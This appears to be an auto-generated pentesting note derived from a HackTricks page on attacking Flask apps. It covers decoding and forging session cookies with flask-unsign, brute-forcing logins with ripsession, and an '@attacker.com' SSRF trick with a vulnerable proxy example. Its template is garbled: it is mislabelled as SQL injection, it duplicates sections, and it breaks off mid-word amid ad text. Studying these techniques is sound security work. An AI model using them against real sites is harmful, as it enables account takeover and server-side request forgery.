# Flask

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5D59EFA74D0EE226`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/pentesting-web/flask.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/flask.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Online Flask coockies decoder: https://www.kirsle.net/wizards/flask-session.cgi

## Concept

Online Flask coockies decoder: https://www.kirsle.net/wizards/flask-session.cgi

## Objective

Reproduce the documented solution for Flask and recover the flag.

## Prerequisites

- Install: pip3 install flask-unsign

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Manual
- Flask-Unsign
- RIPsession
- Flask Proxy to SSRF

## Tools

sqlmap, python

## Phases

### analysis: Manual

Get the first part of the cookie until the first point and Base64 decode it> The cookie is also signed using a password

```bash
echo "ImhlbGxvIg" | base64 -d
```

### analysis: **Flask-Unsign**

Command line tool to fetch, decode, brute-force and craft session cookies of a Flask application by guessing secret keys. {% embed url="https://pypi.org/project/flask-unsign/" %}

```bash
pip3 install flask-unsign
```

### analysis: **RIPsession**

Command line tool to brute-force websites using cookies crafted with flask-unsign. {% embed url="https://github.com/Tagvi/ripsession" %}

```bash
ripsession -u {target_ip} -c "{'logged_in': True, 'username': 'changeMe'}" -s password123 -f "user doesn't exist" -w wordlist.txt
```

### analysis: Flask Proxy to SSRF

In this writeup it's explained how Flask allows a request starting with the charcter "@": Which in the following scenario: Could allow to introduce something like "@attacker.com" in order to cause a SSRF. Use Trickest to easily build and automate workflows powered by the world's most advanced community tools.\ Get Access Today: {% embed url="https://trickest.com/?utm_source=hacktricks&utm_medium=banner&utm_campaign=ppc&utm_content=flask" %} Learn AWS hacking from zero to hero with htARTE (HackTr

Documented artifact:
GET @/ HTTP/1.1
Host: target.com
Connection: close

### analysis: Flask Proxy to SSRF (command 2)

In this writeup it's explained how Flask allows a request starting with the charcter "@": Which in the following scenario: Could allow to introduce something like "@attacker.com" in order to cause a SSRF. Use Trickest to easily build and automate workflows powered by the world's most advanced community tools.\ Get Access Today: {% embed url="https://trickest.com/?utm_source=hacktricks&utm_medium=banner&utm_campaign=ppc&utm_content=flask" %} Learn AWS hacking from zero to hero with htARTE (HackTr

```python
from flask import Flask
from requests import get

app = Flask('__main__')
SITE_NAME = 'https://google.com/'

@app.route('/', defaults={'path': ''})
@app.route('/')
def proxy(path):
  return get(f'{SITE_NAME}{path}').content

app.run(host='0.0.0.0', port=8080)
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/pentesting-web/flask.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/flask.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
